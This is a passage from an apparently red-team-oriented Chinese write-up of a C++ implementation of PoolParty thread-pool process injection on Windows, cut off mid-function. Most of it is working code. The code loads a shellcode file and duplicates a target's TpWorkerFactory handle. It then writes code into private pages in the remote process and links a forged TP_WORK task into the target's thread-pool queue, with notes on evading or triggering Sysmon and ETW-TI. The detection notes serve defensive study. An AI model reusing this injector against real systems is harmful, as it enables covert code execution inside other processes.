        std::string ev = getEnv(env);
        if (!ev.empty()) { dst = ev; return 0; }
        std::string s; bool p = false;
        if (!jStr(jk, s, p)) return 3;
        if (p) dst = s;
        return 0; };
    // 数值层：CLI 要求十进制非零 uint32，环境变量要求十进制 uint32，JSON 要求非负且可精确转为 uint32；
    // 按来源分别返回 1 或 3，避免 PID/队列下标/构建号被截断。
    auto mergeU32 = [&](const char* opt, const char* env, const char* jk, DWORD& dst) -> int {
        if (cli.count(opt)) return parseDecU32(cli[opt], dst) && dst ? 0 : 1;
        std::string ev = getEnv(env);
        if (!ev.empty()) return parseDecU32(ev, dst) ? 0 : 3;
        double d = 0; bool p = false;
        if (!jNum(jk, d, p)) return 3;
        if (p) {
            if (d < 1 || d > 0xFFFFFFFFULL || d != static_cast<double>(static_cast<DWORD>(d))) return 3;
            dst = static_cast<DWORD>(d);
        }
        return 0; };
    // <TARGET_PID> 合并：CLI 非法归 1，环境变量/JSON 非法归 3。
    int r = mergeU32("pid", "CSKF_TARGET_PID", "target_pid", cfg.pid);
    if (r) { err = r == 1 ? "E_ARG: invalid --pid" : "E_VERIFY: CSKF_TARGET_PID/target_pid invalid"; return r; }
    // <SHELLCODE_FILE> 与 <LOG_LEVEL> 合并；字段类型不符归 3(E_VERIFY)。
    if ((r = mergeStr("shellcode", "CSKF_SHELLCODE_FILE", "shellcode_file", cfg.shellcode))) {
        err = "E_VERIFY: shellcode_file type"; return r;
    }
    if ((r = mergeStr("log-level", "CSKF_LOG_LEVEL", "log_level", cfg.logLevelStr))) {
        err = "E_VERIFY: log_level type"; return r;
    }
    // 日志级别必须可解析为 DEBUG/INFO/WARN/ERROR，否则归 3(E_VERIFY)。
    Level lv;
    if (!parseLevel(cfg.logLevelStr, lv)) { err = "E_VERIFY: invalid LOG_LEVEL"; return 3; }
    // queue_index 取 0..2（对应 TP_POOL.TaskQueue[3]），默认 1 来自上游逆向，越界归 3。
    DWORD qi = static_cast<DWORD>(cfg.queueIndex);
    if ((r = mergeU32("queue-index", "", "queue_index", qi))) { err = "E_VERIFY: queue_index invalid"; return r; }
    if (qi > 2) { err = "E_VERIFY: queue_index out of range"; return 3; }
    cfg.queueIndex = static_cast<int>(qi);
    // layout_build 用于与 RtlGetVersion 构建号核对；layout_source 记录偏移复核来源，
    // 限长 200 字符以避免打印未脱敏主机信息。
    if ((r = mergeU32("layout-build", "", "layout_build", cfg.expectBuild))) { err = "E_VERIFY: layout_build invalid"; return r; }
    if ((r = mergeStr("layout-source", "", "layout_source", cfg.layoutSource))) { err = "E_VERIFY: layout_source type"; return r; }
    if (cfg.layoutSource.size() > 200) { err = "E_VERIFY: layout_source too long"; return 3; }
    // 桩路径 1..260 字符、PID 不为 0/4 的基础护栏；更严格的系统映像检查在 guardTarget 完成。
    if (cfg.shellcode.empty() || cfg.shellcode.size() > kMaxPath) { err = "E_ARG: shellcode path invalid"; return 1; }
    if (cfg.pid == 0 || cfg.pid == 4) { err = "E_ARG: forbidden PID"; return 1; }
    // 遍历 JSON 顶层字段：识别 6 个自有配置字段与 19 个偏移键；偏移值须为非负数值，
    // 未知字段只计数并记一次 config.unknown WARN，不打印字段名与值。
    int unknown = 0;
    if (hasJson) {
        for (const auto& kv : *root.obj) {
            // 白名单 6 字段；命中 kOffsetFields 的键写入 cfg.offsets，类型非法或负值归 3(E_VERIFY)。
            bool known = kv.first == "target_pid" || kv.first == "shellcode_file" || kv.first == "log_level" || kv.first == "queue_index" || kv.first == "layout_build" || kv.first == "layout_source";
            for (const auto& f : kOffsetFields) if (kv.first == f.name) {
                known = true;
                if (kv.second.t != Json::Num || kv.second.num < 0) { err = "E_VERIFY: bad offset " + kv.first; return 3; }
                cfg.offsets[kv.first] = static_cast<size_t>(kv.second.num);
            }
            if (!known) ++unknown;
        }
        // 仅输出未知字段数量，避免日志泄露配置内容。
        if (unknown) log.emit(Level::WARN, "config.unknown", 0, "unknown JSON fields ignored", "", ",\"count\":" + std::to_string(unknown));
    }
    // 解析可重复的 --offset <name>=<value>：键须在 kOffsetFields 中，值由 parseU64 支持
    // 0x 十六进制或十进制，命令行偏移优先并覆盖 JSON 同名键。
    for (const auto& ov : offArgs) { // --offset 优先于 JSON
        size_t eq = ov.find('='); std::string k = eq == std::string::npos ? "" : ov.substr(0, eq);
        unsigned long long n = 0; bool known = false;
        for (const auto& f : kOffsetFields) if (f.name == k) known = true;
        // 未知键名、缺 = 或非法数值返回 1(E_ARG)；合法值写入 cfg.offsets。
        if (!known || !parseU64(ov.substr(eq + 1), n)) { err = "E_ARG: invalid --offset " + k; return 1; }
        cfg.offsets[k] = static_cast<size_t>(n);
    }
    // 返回 -1 表示配置与偏移收集完成，由 run 继续构建号识别与布局选择。
    return -1;
}
```

条件：见卡头前提；本段另需按 D02 提供命令行、环境变量或可选 JSON；显式 `--config`/`CSKF_CONFIG` 路径必须存在且可读，否则退出 1。
检测/噪声：读取环境变量与配置文件属于本机操作，不创建进程或操作线程池；未知字段只输出 `config.unknown` 计数 WARN，不打印字段名与值。

### 6. 布局一致性校验、解除条件与按构建号选择布局

`validateLayout` 检查 19 项偏移均非 `kUnset`、WFBI 四项固定偏移、对齐约束与结构尺寸包含关系；`selectLayout` 按 `RtlGetVersion` 构建号选基础布局再用注入偏移覆盖。失败时 `printReleaseConditions` 输出 `layout.reject` 与 WinDbg/`--offset`/`--selftest` 解除条件，随后退出 3（`E_VERSION`）。

```cpp
// PoolParty线程池注入.cpp 第 6/10 段：布局一致性校验、解除条件与按构建号选择布局
// validateLayout：校验注入布局的完整性、WFBI 固定偏移、对齐与结构尺寸包含关系。
// 输入 Layout，输出 why 原因；返回 true 表示 19 项偏移内部一致、可安全用于远程读写，
// 否则返回 false，由 selectLayout 打印 E_VERSION 解除条件并退出 3。
static bool validateLayout(const Layout& l, std::string& why) {
    // 要求 verified 为 true 且 19 项偏移均不为 kUnset，缺任一项都拒绝执行。
    if (!l.verified) { why = "layout not verified"; return false; }
    const size_t f[] = { l.wfb_start_routine,l.wfb_start_parameter,l.wfb_process_id,l.wfb_total_worker_count,
        l.pool_task_queue,l.pool_queue_stride,l.pool_size,l.queue_list_entry,l.task_callbacks,l.task_list_entry, l.task_size,l.task_cb_execute,l.task_cb_size,l.cleanup_callback,l.cleanup_pool,l.cleanup_size,
        l.work_task,l.work_workstate,l.work_size };
    for (size_t v : f) if (v == kUnset) { why = "offset unset"; return false; }
    // WFBI 四项偏移必须与 static_assert 固化的 120 字节布局一致（0x48/0x50/0x58/0x34）。
    if (l.wfb_start_routine != 0x48 || l.wfb_start_parameter != 0x50 || l.wfb_process_id != 0x58 || l.wfb_total_worker_count != 0x34) { why = "WFBI offsets mismatch"; return false; }
    // 队列步长 0x18..0x200 且 8 字节对齐；LIST_ENTRY.Flink 位于队列头 +0x00；
    // 指针类字段均须 8 字节对齐，防止按错位偏移读写目标内存。
    if (l.pool_queue_stride < 0x18 || l.pool_queue_stride > 0x200 || l.pool_queue_stride % 8 || l.queue_list_entry != 0 || l.pool_task_queue % 8 || l.task_callbacks % 8 ||
        l.task_cb_execute % 8 || l.cleanup_callback % 8 || l.cleanup_pool % 8) { why = "invalid alignment/stride"; return false; }
    // 结构尺寸上下界与字段包含关系校验（回调表/任务/清理成员/工作对象/池与队列数组），
    // 任一越界或重叠即返回 false 并写明原因。
    if (l.task_cb_size < 0x10 || l.task_cb_size > 0x100 || l.task_cb_execute + 8 > l.task_cb_size || l.task_size < 0x20 || l.task_size > 0x200 || l.task_list_entry + 0x10 > l.task_size ||
        l.cleanup_size < 0x80 || l.cleanup_size > 0x1000 || l.cleanup_callback + 8 > l.cleanup_size || l.cleanup_pool + 8 > l.cleanup_size || l.work_size < 0x100 || l.work_size > 0x1000 ||
        l.work_task + l.task_size > l.work_size || l.work_workstate + 4 > l.work_size || l.pool_size < 0x100 || l.pool_size > 0x10000 || l.pool_task_queue + 3 * l.pool_queue_stride > l.pool_size) {
        why = "structure size/offset consistency failed"; return false;
    }
    // 全部一致性检查通过，布局可用于后续远程指针读写。
    return true;
}
// printReleaseConditions：当构建号无已复核布局时输出 layout.reject ERROR 与中文解除条件；
// 输入构建号与 Logger，不触碰目标进程。
static void printReleaseConditions(DWORD build, const Logger& log) {
    // 写 layout.reject 事件，err 为 E_VERSION 并附 build 扩展字段。
    log.emit(Level::ERROR, "layout.reject", 3, "no verified layout for target build", "E_VERSION: build " + std::to_string(build) + " has no verified offsets", ",\"build\":" + std::to_string(build));
    // 向 stderr 打印 WinDbg/PDB 需复核的私有结构、19 项偏移注入方式、layout_source 与 --selftest 步骤。
    std::fprintf(stderr, "E_VERSION: 构建号 %lu 无已复核布局。解除条件：\n" "  1) 在目标构建号（含 UBR）用 WinDbg/PDB 复核偏移：dt ntdll!_FULL_TP_POOL / _TPP_QUEUE /"
        " _TPP_CLEANUP_GROUP_MEMBER / _TP_TASK / _TP_TASK_CALLBACKS / _FULL_TP_WORK\n" "  2) 用 --offset <name>=<value> 或 JSON 同名字段注入全部 19 项，并用 --layout-source 注明来源与日期；\n"
        "  3) 先运行 --selftest 校验配置与布局一致性；4) --offset-help 查看键名。\n", static_cast<unsigned long>(build));
}
// selectLayout：按 RtlGetVersion 构建号从 kLayoutTable 选择基础布局，再用 cfg.offsets 覆盖偏移
// 并调用 validateLayout；返回 Layout，verified=false 时已打印解除条件，run 据此退出 3。
static Layout selectLayout(DWORD build, const Config& cfg, const Logger& log) {
    // 先查内置表；未列出的构建号仅设置 build 与标签，19 项偏移全部保持 kUnset。
    Layout chosen; bool found = false;
    for (const auto& l : kLayoutTable) if (l.build == build) { chosen = l; found = true; break; }
    if (!found) { chosen.build = build; chosen.label = "unlisted Win10/11 build"; }
    // 用命令行或 JSON 注入的偏移逐项覆盖 chosen 的对应成员。
    for (const auto& f : kOffsetFields) {
        auto it = cfg.offsets.find(f.name);
        if (it != cfg.offsets.end()) chosen.*(f.member) = it->second;
    }
    // 只要提供了偏移即置 verified=true，来源取 layout_source 或「未声明来源」默认说明。
    if (!cfg.offsets.empty()) {
        chosen.verified = true;
        chosen.source = cfg.layoutSource.empty() ? "operator-injected (source not declared)" : cfg.layoutSource;
    }
    // 无内置表项且无注入偏移，或一致性校验失败：打印解除条件并清除 verified，使 run 退出 3。
    std::string why;
    if ((!found && cfg.offsets.empty()) || !validateLayout(chosen, why)) { printReleaseConditions(build, log); chosen.verified = false; return chosen; }
    // 校验通过记录 layout.select INFO（build 与 offsets=19），返回已复核布局。
    log.emit(Level::INFO, "layout.select", 0, "verified layout selected", "", ",\"build\":" + std::to_string(build) + ",\"offsets\":19");
    return chosen;
}
```

条件：见卡头前提；本段另需已由 `RtlGetVersion` 取得构建号，且 19 项偏移已在目标构建号（含 UBR）用 PDB/WinDbg 复核后通过 `--offset` 或 JSON 注入。
检测/噪声：本段只产生本程序自产日志（`layout.reject`/`layout.select`）与 stderr 解除条件文本；无独立行为，随主流程（run）触发，不触碰目标进程。

### 7. ntdll 导出解析与目标进程防误操作护栏

`resolve` 从已加载的 `ntdll.dll` 取 10 个原生导出；`guardTarget` 先以 `0x1000` 查询权限打开目标，核对系统映像名黑名单、`ProcessProtectionInformation=0x3D` 保护级别与 `IsWow64Process2` 原生 AMD64 架构，再以 `0x478` 重新打开。返回 `-1` 表示通过，否则关闭已打开句柄并返回 3/4。

```cpp
// PoolParty线程池注入.cpp 第 7/10 段：ntdll 导出解析与目标进程防误操作护栏
// ------------------------------ 原生导出与护栏 ------------------------------
// Native：汇总 10 个 ntdll 导出函数指针，避免链接 ntdll.lib；任一为空即视为环境不满足。
struct Native {
    PFN_RtlGetVersion ver = nullptr; PFN_RtlStatusToDos dos = nullptr;
    PFN_NtAllocEx alloc = nullptr; PFN_NtWrite write = nullptr; PFN_NtRead read = nullptr;
    PFN_NtProtect protect = nullptr; PFN_NtFree freeMem = nullptr;
    PFN_NtQueryProcess qp = nullptr; PFN_NtQueryObject qo = nullptr; PFN_NtQueryWf qwf = nullptr; };
// resolve：从已加载的 ntdll.dll 解析 10 个原生/Win32 导出。输入/输出 Native；
// 返回 true 表示全部指针非空，失败时 run 记 ntdll.resolve ERROR 并退出 3(E_VERIFY)。
static bool resolve(Native& n) {
    // GetModuleHandleW 取已加载 ntdll 基址（不增加引用计数）；lambda g 复用 GetProcAddress。
    HMODULE h = GetModuleHandleW(L"ntdll.dll"); if (!h) return false;
    auto g = [&](const char* s) { return GetProcAddress(h, s); };
    // 逐项解析版本/状态转换与 Nt* 导出；全部指针非空才判定解析成功。
    n.ver=(PFN_RtlGetVersion)g("RtlGetVersion"); n.dos=(PFN_RtlStatusToDos)g("RtlNtStatusToDosError");
    n.alloc=(PFN_NtAllocEx)g("NtAllocateVirtualMemoryEx"); n.write=(PFN_NtWrite)g("NtWriteVirtualMemory");
    n.read=(PFN_NtRead)g("NtReadVirtualMemory"); n.protect=(PFN_NtProtect)g("NtProtectVirtualMemory");
    n.freeMem=(PFN_NtFree)g("NtFreeVirtualMemory"); n.qp=(PFN_NtQueryProcess)g("NtQueryInformationProcess");
    n.qo=(PFN_NtQueryObject)g("NtQueryObject"); n.qwf=(PFN_NtQueryWf)g("NtQueryInformationWorkerFactory");
    return n.ver && n.dos && n.alloc && n.write && n.read && n.protect && n.freeMem && n.qp && n.qo && n.qwf;
}
// guardTarget：目标进程防误操作护栏。先用 0x1000 查询权限打开，核对系统映像名黑名单、
// PS_PROTECTION 与原生 AMD64 架构；通过后以 0x478 重新打开供后续操作。
// 输入 pid/Native/Logger，输出 hProc 与 err；返回 -1 表示通过，正数 3/4 为退出码且已关闭句柄。
static int guardTarget(HANDLE& hProc, DWORD pid, const Native& n, const Logger& log, std::string& err) {
    // bail lambda：统一失败出口，关闭已打开句柄、写 ERROR 日志（带 pid）并返回指定退出码。
    auto bail = [&](int code, const char* ev, const char* msg) -> int {
        err = msg; if (hProc) { CloseHandle(hProc); hProc = nullptr; }
        log.emit(Level::ERROR, ev, code, msg, err, ",\"pid\":" + std::to_string(pid)); return code;
    };
    // 先用最小 PROCESS_QUERY_LIMITED_INFORMATION 打开；GetProcessImageFileNameA 取 NT 路径
    // （psapi 由 kernel32 转发），失败归 4(E_PERM)。
    hProc = OpenProcess(kQueryLimited, FALSE, pid);
    if (!hProc) return bail(4, "process.open", "E_PERM: OpenProcess(query limited) failed");
    char image[MAX_PATH] {}; DWORD len = GetProcessImageFileNameA(hProc, image, MAX_PATH); // psapi 由 kernel32 转发
    if (!len) return bail(4, "process.guard", "E_PERM: target image name unavailable");
    // 取路径末段文件名并与 12 个系统/关键进程名不区分大小写比较；命中归 3(E_VERIFY)。
    std::string full(image, len);
    std::string base = full.substr(full.find_last_of("\\/") == std::string::npos ? 0 : full.find_last_of("\\/") + 1);
    static const char* kBlock[] = { "system","registry","memcompression","smss.exe","csrss.exe", "wininit.exe","services.exe","lsass.exe","winlogon.exe","svchost.exe","lsaiso.exe","dwm.exe" };
    for (const char* b : kBlock) if (!_stricmp(base.c_str(), b)) return bail(3, "process.guard", "E_VERIFY: forbidden system image");
    // ProcessProtectionInformation(0x3D) 读取 _PS_PROTECTION；Level 低 3 位 Type != 0 表示受保护/PPL，拒绝。
    PS_PROTECTION_C prot {}; ULONG ret = 0;
    // ProcessProtectionInformation=0x3D：_PS_PROTECTION.Level 低 3 位 Type != 0 即受保护/PPL。
    if (NT_SUCCESS(n.qp(hProc, kProcessProtectionInfo, &prot, sizeof(prot), &ret)) && (prot.Level & 0x07))
        return bail(3, "process.guard", "E_VERIFY: protected/PPL target");
    // IsWow64Process2 要求进程与本机均为原生 AMD64（pm 为 UNKNOWN/AMD64 且 nm 为 AMD64）；
    // WOW64/32 位目标结构布局不同，拒绝归 3(E_VERIFY)。
    USHORT pm = 0, nm = 0;
    if (!IsWow64Process2(hProc, &pm, &nm) || !((pm == IMAGE_FILE_MACHINE_UNKNOWN || pm == IMAGE_FILE_MACHINE_AMD64) && nm == IMAGE_FILE_MACHINE_AMD64))
        return bail(3, "process.guard", "E_VERIFY: target is not native AMD64");
    // 关闭查询句柄后以 0x478 重新打开（含 VM_WRITE/VM_OPERATION/DUP_HANDLE），失败归 4(E_PERM)；
    // 通过记 process.guard INFO 并返回 -1。
    CloseHandle(hProc);
    hProc = OpenProcess(kTargetAccess, FALSE, pid); // 0x478：含 VM_WRITE/VM_OPERATION/DUP_HANDLE
    if (!hProc) return bail(4, "process.open", "E_PERM: OpenProcess(0x478) failed");
    log.emit(Level::INFO, "process.guard", 0, "target guards passed", "", ",\"pid\":" + std::to_string(pid));
    return -1;
}
```

条件：见卡头前提；本段另需目标非 PID 0/4 与当前进程、非系统关键映像名、非受保护/PPL 且为原生 AMD64，对目标具备查询与 `0x478` 打开权限。
检测/噪声：`OpenProcess`（先 0x1000 再 0x478）与 `GetProcessImageFileNameA` 可能被 Sysmon 10（`ProcessAccess`）记录，权限类失败归 4（`E_PERM`）；护栏拒绝时不复制句柄、不读写远程内存。

### 8. 句柄快照枚举与 TpWorkerFactory 句柄复制

`queryGrow` 用自适应缓冲查询 `ProcessHandleInformation=51` 与 `ObjectTypeInformation=2`，最多重试 8 次、上限 16 MiB。`findWorkerFactory` 遍历目标句柄，筛选 `GrantedAccess` 含 `0x8` 的候选并 `DuplicateHandle` 后查类型名，命中 `"TpWorkerFactory"` 即保留副本；返回 `-1` 表示找到，2 为枚举失败，3 为无可用工厂句柄。

```cpp
// PoolParty线程池注入.cpp 第 8/10 段：句柄快照枚举与 TpWorkerFactory 句柄复制
// queryGrow：自适应缓冲查询封装。先以 0x10000 字节调用 NtQueryInformationProcess(51) 或
// NtQueryObject(2)，遇 STATUS_INFO_LENGTH_MISMATCH/BUFFER_TOO_SMALL/BUFFER_OVERFLOW 时
// 按返回长度或倍增扩容重试最多 8 次（上限 16 MiB）；输出 buf/err，成功返回 true。
static bool queryGrow(HANDLE h, ULONG cls, const Native& n, std::vector<BYTE>& buf, std::string& err) {
    // 初始 64 KiB 缓冲，每轮清零并接收实际返回长度 ret。
    ULONG len = 0x10000;
    for (int i = 0; i < 8; ++i) {
        buf.assign(len, 0); ULONG ret = 0;
        // 按 cls 分派到 qp 或 qo；STATUS_SUCCESS 时将 buf 收缩到实际返回长度。
        // ProcessHandleInformation(51) 查进程句柄快照；ObjectTypeInformation(2) 查句柄类型名。
        NTSTATUS st = (cls == kProcessHandleInfo) ? n.qp(h, cls, buf.data(), len, &ret) : n.qo(h, cls, buf.data(), len, &ret);
        if (st == STATUS_SUCCESS) { buf.resize(ret && ret <= len ? ret : len); return true; }
        // 长度不足类状态按 ret+0x1000 或倍增扩容；超过 16 MiB 或不再增长即放弃重试。
        if (st == STATUS_INFO_LENGTH_MISMATCH || st == STATUS_BUFFER_TOO_SMALL || st == STATUS_BUFFER_OVERFLOW) {
            ULONG next = (ret > len && ret <= (16u << 20)) ? ret + 0x1000 : len * 2;
            if (next <= len || next > (16u << 20)) break;
            len = next; continue;
        }
        // 其他 NTSTATUS 记入 err 并失败；8 次重试耗尽记 "retry exhausted"。
        err = hexSt(st); return false;
    }
    err = "retry exhausted"; return false;
}
// findWorkerFactory：枚举目标句柄并复制出类型名 "TpWorkerFactory" 且带 0x8 查询权限的句柄。
// 输入 hProc/Native/Logger，输出 hWf 与 err；返回 -1 表示找到，2 表示快照失败，3 表示无可用句柄。
static int findWorkerFactory(HANDLE hProc, const Native& n, HANDLE& hWf, const Logger& log, std::string& err) {
    // 先取 ProcessHandleInformation(51) 快照；校验头长度与 NumberOfHandles 一致，
    // 且句柄数不超过 100000，防止 Handles 数组越界访问。
    std::vector<BYTE> snap, tbuf;
    if (!queryGrow(hProc, kProcessHandleInfo, n, snap, err) || snap.size() < sizeof(HANDLE_SNAP_C)) {
        log.emit(Level::ERROR, "handle.snapshot", 2, "cannot enumerate target handles", "E_INTERNAL: " + err); return 2;
    }
    auto* info = reinterpret_cast<HANDLE_SNAP_C*>(snap.data());
    size_t cnt = static_cast<size_t>(info->NumberOfHandles);
    if (cnt > 100000 || offsetof(HANDLE_SNAP_C, Handles) + cnt * sizeof(HANDLE_ENTRY_C) > snap.size()) {
        log.emit(Level::ERROR, "handle.snapshot", 3, "inconsistent handle snapshot", "E_VERIFY: count mismatch"); return 3;
    }
    // 逐个检查句柄值非空且 GrantedAccess 含 kWfQueryAccess(0x8)，否则跳过。
    for (size_t i = 0; i < cnt; ++i) {
        const auto& e = info->Handles[i];
        if (!e.HandleValue || !(e.GrantedAccess & kWfQueryAccess)) continue; // 需 0x8 查询权限
        // NtQueryObject 只接受本进程句柄；DuplicateHandle 跨进程复制（DUPLICATE_SAME_ACCESS），失败跳过。
        // NtQueryObject 只接受本进程句柄；先 DuplicateHandle，类型不符则立即关闭副本。
        HANDLE dup = nullptr;
        if (!DuplicateHandle(hProc, e.HandleValue, GetCurrentProcess(), &dup, 0, FALSE, DUPLICATE_SAME_ACCESS)) continue;
        // 用 queryGrow(dup, ObjectTypeInformation=2) 取 OBJECT_TYPE_C，检查 TypeName 长度合理并提取宽字符串。
        std::string terr;
        bool ok = queryGrow(dup, kObjectTypeInfo, n, tbuf, terr) && tbuf.size() >= sizeof(OBJECT_TYPE_C);
        auto* ot = ok ? reinterpret_cast<OBJECT_TYPE_C*>(tbuf.data()) : nullptr;
        bool hit = ot && ot->TypeName.Buffer && ot->TypeName.Length && ot->TypeName.Length <= 512 && ot->TypeName.Length <= tbuf.size();
        std::wstring tn;
        if (hit) tn.assign(reinterpret_cast<const wchar_t*>(ot->TypeName.Buffer), ot->TypeName.Length / sizeof(wchar_t));
        // 类型名须与 L"TpWorkerFactory" 不区分大小写相等；命中则保留副本到 hWf，否则 CloseHandle 继续。
        if (!hit || _wcsicmp(tn.c_str(), L"TpWorkerFactory")) { CloseHandle(dup); continue; }
        hWf = dup;
        log.emit(Level::INFO, "handle.dup", 0, "duplicated TpWorkerFactory handle"); return -1;
    }
    // 遍历结束未命中：写 E_VERIFY 错误与 handle.dup ERROR(3)，不修改 hWf。
    err = "E_VERIFY: no queryable TpWorkerFactory handle";
    log.emit(Level::ERROR, "handle.dup", 3, "target has no usable worker factory", err); return 3;
}
```

条件：见卡头前提；本段另需目标已存在活跃线程池且持有可被 `PROCESS_DUP_HANDLE` 复制、具备 `WORKER_FACTORY_QUERY_INFORMATION(0x8)` 权限的 `TpWorkerFactory` 句柄。
检测/噪声：`DuplicateHandle` 与 `NtQueryInformationProcess`/`NtQueryObject` 可伴随 Sysmon 10（`ProcessAccess`，`GrantedAccess` 含 `0x40`）出现；非目标类型副本随即 `CloseHandle`，无队列或内存改动。

### 9. 远程读写封装与 RAII 失败回滚

`wr`/`rd` 封装 `NtWriteVirtualMemory` 与 `NtReadVirtualMemory` 并校验实读/实写字节数，把 NTSTATUS 或短读写归类为退出码与短码。`Undo` 在析构时按「先恢复原队首 `Blink`、再恢复队列头 `Flink`」顺序写回并释放两块私有页，成功路径须显式 `disarm` 以免破坏已入队任务。

```cpp
// PoolParty线程池注入.cpp 第 9/10 段：远程读写封装与 RAII 失败回滚
// ------------------------------ 读写封装与失败回滚 ------------------------------
// wr：封装 NtWriteVirtualMemory 并校验实写字节数。输入目标句柄、原生写入指针、地址、数据、大小、
// Logger、事件名与输出状态；成功返回 true 并记 DEBUG 日志，失败写 ERROR 日志并按 NTSTATUS/短写分类。
static bool wr(HANDLE hp, PFN_NtWrite fn, PVOID addr, const void* data, SIZE_T size, const Logger& log, const char* ev, std::string& err, std::string& stxt, int& rc) {
    // 调用原生写入；失败或短写时 stxt 记十六进制 NTSTATUS，短写归 3(E_VERIFY)，
    // API 失败按 rcFromNt 归类，日志附 ntstatus 与 bytes 扩展字段。
    SIZE_T done = 0; NTSTATUS st = fn(hp, addr, const_cast<void*>(data), size, &done);
    if (!NT_SUCCESS(st) || done != size) {
        stxt = hexSt(st); rc = NT_SUCCESS(st) ? 3 : rcFromNt(st, err);
        if (NT_SUCCESS(st)) err = "E_VERIFY: short write";
        log.emit(Level::ERROR, ev, rc, "remote write failed", err + ": " + stxt, ",\"ntstatus\":\"" + stxt + "\",\"bytes\":" + std::to_string(done)); return false;
    }
    // 成功仅记 DEBUG 日志与写入字节数，不打印桩内容。
    log.emit(Level::DEBUG, ev, 0, "remote write ok", "", ",\"bytes\":" + std::to_string(size)); return true;
}
// rd：封装 NtReadVirtualMemory 并校验实读字节数；NT_SUCCESS 但短读归 3(E_VERIFY)，
// 其他失败按 rcFromNt 归类并写 err/stxt/rc；不记日志，由调用方统一报告。
static bool rd(HANDLE hp, PFN_NtRead fn, PVOID addr, void* out, SIZE_T size, std::string& err, std::string& stxt, int& rc) {
    // 读取指定大小到 out；实读不足 size 即视为失败，避免用不完整数据校验队列指针。
    SIZE_T done = 0; NTSTATUS st = fn(hp, addr, out, size, &done);
    if (!NT_SUCCESS(st) || done != size) {
        stxt = hexSt(st); rc = NT_SUCCESS(st) ? 3 : rcFromNt(st, err);
        if (NT_SUCCESS(st)) err = "E_VERIFY: short read"; return false;
    }
    return true;
}
// Undo：RAII 失败回滚器，持有两块私有页地址/大小与队列头、原 Flink、原队首 Blink 地址；
// armed 为 true 时析构调用 rollback，成功路径须显式 disarm 以保留已入队任务。
// RAII 回滚：成功路径 disarm；失败路径先恢复原队首 Blink、再恢复队列头 Flink，最后释放私有页。
struct Undo {
    bool armed = false; HANDLE hp = nullptr; PFN_NtWrite w = nullptr; PFN_NtFree f = nullptr; Logger* log = nullptr;
    PVOID code = nullptr, obj = nullptr, head = nullptr, oldFlink = nullptr, oldFlinkBlink = nullptr;
    SIZE_T codeSz = 0, objSz = 0;
    // 析构自动触发回滚；disarm 解除警戒，防止任务已被出队时撤销链表破坏目标池。
    ~Undo() { rollback(); }
    void disarm() { armed = false; }
    // rollback 先检查并清除 armed 防重复执行；若队列指针已保存，按「先恢复原队首 Blink、
    // 再恢复队列头 Flink」顺序写回，随后按 MEM_RELEASE 释放任务对象页与代码页。
    void rollback() {
        if (!armed) return;
        armed = false;
        if (w && head && oldFlinkBlink) {
            SIZE_T done = 0;
            w(hp, oldFlinkBlink, &head, sizeof(PVOID), &done);
            w(hp, head, &oldFlink, sizeof(PVOID), &done);
        }
        if (f) {
            if (obj) { SIZE_T z = 0; f(hp, &obj, &z, MEM_RELEASE); }
            if (code) { SIZE_T z = 0; f(hp, &code, &z, MEM_RELEASE); }
        }
        // 只要曾登记回滚（含尚未写入队列的阶段）就记录 cleanup.rollback WARN，便于审计失败路径。
        if (log) log->emit(Level::WARN, "cleanup.rollback", 0, "restored queue pointers and released private pages");
    } };
```

条件：见卡头前提；本段另需已取得目标进程句柄、原队列头 `Flink`/原队首 `Blink` 地址与两块私有页地址，才登记完整回滚上下文。
检测/噪声：失败回滚的跨进程写入与 `NtFreeVirtualMemory(MEM_RELEASE)` 可被 ETW-TI 的 `WRITEVM` 观测，并输出 `cleanup.rollback` WARN；成功路径 `disarm` 不触发回滚。

### 10. 主流程 run 与程序入口 main

`run` 串联配置/构建号/布局校验、桩加载、目标护栏、工厂句柄复制、`NtQueryInformationWorkerFactory` 定位 `TP_POOL`、队列头回指校验、两块私有页分配写入、伪造 `FULL_TP_WORK`/`TP_TASK` 与环形双向链表插入。`--selftest` 在此提前返回 0；成功返回 0 并记 `trigger.queued` 与 `cleanup.deferred`，失败由 `Undo` 回滚并关闭句柄；`main` 仅转调 `run`。

```cpp
// PoolParty线程池注入.cpp 第 10/10 段：主流程 run 与程序入口 main
// ------------------------------ 主流程 ------------------------------
// run：PoolParty 主流程。先按默认级别构造 Logger 并合并配置，核对构建号与已复核布局；
// --selftest 只校验配置与布局后返回 0；正常路径读取桩、护栏与复制 TpWorkerFactory 句柄、
// 查询 WFBI 定位 TP_POOL、校验队列头、分配/写入两块私有页、链入伪造 TP_WORK 任务。
// 输入 argc/argv，输出 stderr JSON Lines；返回 0 成功，1/2/3/4 分别为 E_ARG/E_INTERNAL/E_VERIFY/E_PERM；
// 写入队列头前的任何失败均由 Undo 恢复指针并释放私有页，且所有路径关闭已打开句柄。
static int run(int argc, char** argv) {
    // 先用 CSKF_LOG_LEVEL 或编译宏默认级别构造临时 Logger，供 loadConfig 阶段输出告警。
    Level lv = Level::INFO;
    if (!getEnv("CSKF_LOG_LEVEL").empty()) parseLevel(getEnv("CSKF_LOG_LEVEL"), lv);
    else parseLevel(CSKF_LOG_LEVEL_DEFAULT, lv);
    // loadConfig 返回 0 表示帮助已打印；正数表示配置被拒，写 config.load ERROR 并退出；
    // -1 表示配置就绪，按合并后的 log_level 重建 Logger 并继续。
    Logger log(lv); Config cfg; std::string err;
    int rc = loadConfig(argc, argv, cfg, log, err);
    if (rc == 0) return 0;
    if (rc > 0) { log.emit(Level::ERROR, "config.load", rc, "configuration rejected", err); return rc; }
    parseLevel(cfg.logLevelStr, lv); Logger flog(lv);
    // 解析 10 个 ntdll 导出；缺失即退出 3(E_VERIFY)，此时尚未打开目标进程。
    Native n;
    if (!resolve(n)) { flog.emit(Level::ERROR, "ntdll.resolve", 3, "required ntdll export missing", "E_VERIFY: ntdll exports unavailable"); return 3; }
    // RtlGetVersion 读取构建号；调用失败或低于 Win10 1903(18362) 记 version.query ERROR 并退出 3。
    RTL_OSVERSIONINFOW osv {}; osv.dwOSVersionInfoSize = sizeof(osv);
    NTSTATUS st = n.ver(&osv);
    if (!NT_SUCCESS(st) || osv.dwBuildNumber < 18362) {
        flog.emit(Level::ERROR, "version.query", 3, "unsupported OS build", "E_VERSION: RtlGetVersion failed or build < 18362", ",\"build\":" + std::to_string(osv.dwBuildNumber)); return 3;
    }
    // 若指定 --layout-build/layout_build，必须与 RtlGetVersion 构建号完全一致，防止在误系统上执行。
    DWORD build = osv.dwBuildNumber;
    if (cfg.expectBuild && cfg.expectBuild != build) {
